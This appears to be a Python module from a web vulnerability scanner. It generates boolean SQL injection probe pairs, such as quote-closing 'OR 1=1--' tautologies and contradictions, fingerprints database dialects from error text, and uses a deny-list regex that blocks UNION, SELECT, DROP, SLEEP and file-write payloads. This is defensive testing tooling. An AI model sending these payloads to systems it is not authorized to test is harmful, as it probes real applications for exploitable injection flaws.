"""Bounded, non-extractive SQL boolean payload grammar.

Candidates model common quote/parenthesis/comment contexts. They are only proposals: the
HTTP differential engine must still prove a stable true/false oracle. No UNION, data
selection, stacked statement, filesystem, command, or unbounded delay payload is emitted.
"""

from __future__ import annotations

from dataclasses import dataclass
from hashlib import sha256
import re
from typing import Any


_FORBIDDEN = re.compile(
    r"(?:;|\bunion\b|\bselect\b|\binsert\b|\bupdate\b|\bdelete\b|\bdrop\b|"
    r"\balter\b|\bexec(?:ute)?\b|\bsleep\b|\bbenchmark\b|\bwaitfor\b|"
    r"\bload_file\b|\binto\s+outfile\b)",
    re.IGNORECASE,
)


@dataclass(frozen=True)
class BooleanPayloadPair:
    mode: str
    true: str
    false: str
    lineage: dict[str, Any]

    @property
    def candidate_id(self) -> str:
        material = f"{self.mode}\0{self.true}\0{self.false}"
        return "sql-" + sha256(material.encode("utf-8")).hexdigest()[:12]

    def to_dict(self) -> dict[str, Any]:
        return {
            "mode": self.mode,
            "true": self.true,
            "false": self.false,
            "lineage": {**self.lineage, "candidate_id": self.candidate_id},
        }


def infer_dialect(observed_text: str) -> str:
    lowered = str(observed_text or "").lower()
    markers = (
        ("sqlite", ("sqlite_error", "sqlite error", "sqlite3.")),
        ("mysql", ("mysql", "mariadb", "you have an error in your sql syntax")),
        ("postgresql", ("postgresql", "pg_query", "syntax error at or near")),
        ("mssql", ("sql server", "microsoft ole db", "unclosed quotation mark")),
        ("oracle", ("ora-", "oracle")),
    )
    for dialect, tokens in markers:
        if any(token in lowered for token in tokens):
            return dialect
    return "unknown"


def is_safe_boolean_pair(true_value: str, false_value: str) -> bool:
    values = (str(true_value), str(false_value))
    if any(not value or len(value) > 512 or "\n" in value or "\r" in value for value in values):
        return False
    if any(_FORBIDDEN.search(value) for value in values):
        return False
    normalized_true = values[0]
    normalized_false = values[1]
    for true_predicate, false_predicate in (
        ("1=1", "1=2"),
        ("'1'='1", "'1'='2"),
        ('\"1\"=\"1\"', '\"1\"=\"2\"'),
    ):
        if true_predicate in normalized_true and false_predicate in normalized_false:
            normalized_true = normalized_true.replace(true_predicate, "SAGE_BOOL", 1)
            normalized_false = normalized_false.replace(false_predicate, "SAGE_BOOL", 1)
            break
    return normalized_true == normalized_false


def _pair(
    base: str,
    true_suffix: str,
    false_suffix: str,
    *,
    mode: str,
    context: str,
    dialect: str,
    quote: str,
    parentheses: int,
    comment: str,
) -> BooleanPayloadPair | None:
    true_value = base + true_suffix
    false_value = base + false_suffix
    if not is_safe_boolean_pair(true_value, false_value):
        return None
    return BooleanPayloadPair(
        mode=mode,
        true=true_value,
        false=false_value,
        lineage={
            "generator": "bounded_boolean_grammar_v1",
            "strategy": "tautology_contradiction",
            "context": context,
            "dialect_hint": dialect,
            "base_type": "numeric" if re.fullmatch(r"[-+]?\d+(?:\.\d+)?", base.strip()) else "string",
            "quote": quote,
            "closing_parentheses": parentheses,
            "comment": comment,
            "non_extractive": True,
        },
    )


def generate_boolean_pairs(
    baseline_value: str,
    *,
    observed_text: str = "",
    limit: int = 6,
) -> list[dict[str, Any]]:
    """Return ranked safe context pairs; callers stop after the first proven oracle."""
    base = str(baseline_value or "1")
    dialect = infer_dialect(observed_text)
    numeric = re.fullmatch(r"[-+]?\d+(?:\.\d+)?", base.strip()) is not None
    candidates: list[BooleanPayloadPair | None] = []
    if numeric:
        candidates.append(
            _pair(base, " AND 1=1", " AND 1=2", mode="baseline", context="numeric", dialect=dialect, quote="", parentheses=0, comment="")
        )
    candidates.extend(
        [
            _pair(base, "' AND '1'='1", "' AND '1'='2", mode="paired", context="single_quote_conjunction", dialect=dialect, quote="'", parentheses=0, comment=""),
            _pair(base, "')) OR 1=1--", "')) OR 1=2--", mode="paired", context="single_quote_nested_parentheses", dialect=dialect, quote="'", parentheses=2, comment="--"),
            _pair(base, "') OR 1=1--", "') OR 1=2--", mode="paired", context="single_quote_parenthesis", dialect=dialect, quote="'", parentheses=1, comment="--"),
            _pair(base, "' OR '1'='1'-- ", "' OR '1'='2'-- ", mode="paired", context="single_quote_or_comment", dialect=dialect, quote="'", parentheses=0, comment="-- "),
            _pair(base, '\" OR \"1\"=\"1\"-- ', '\" OR \"1\"=\"2\"-- ', mode="paired", context="double_quote_or_comment", dialect=dialect, quote='\"', parentheses=0, comment="-- "),
        ]
    )
    if dialect == "mysql":
        candidates.insert(
            2 if not numeric else 3,
            _pair(base, "')) OR 1=1#", "')) OR 1=2#", mode="paired", context="mysql_nested_hash_comment", dialect=dialect, quote="'", parentheses=2, comment="#"),
        )
    result: list[dict[str, Any]] = []
    seen: set[tuple[str, str]] = set()
    for candidate in candidates:
        if candidate is None:
            continue
        key = (candidate.true, candidate.false)
        if key in seen:
            continue
        seen.add(key)
        result.append(candidate.to_dict())
        if len(result) >= max(1, min(int(limit), 8)):
            break
    return result
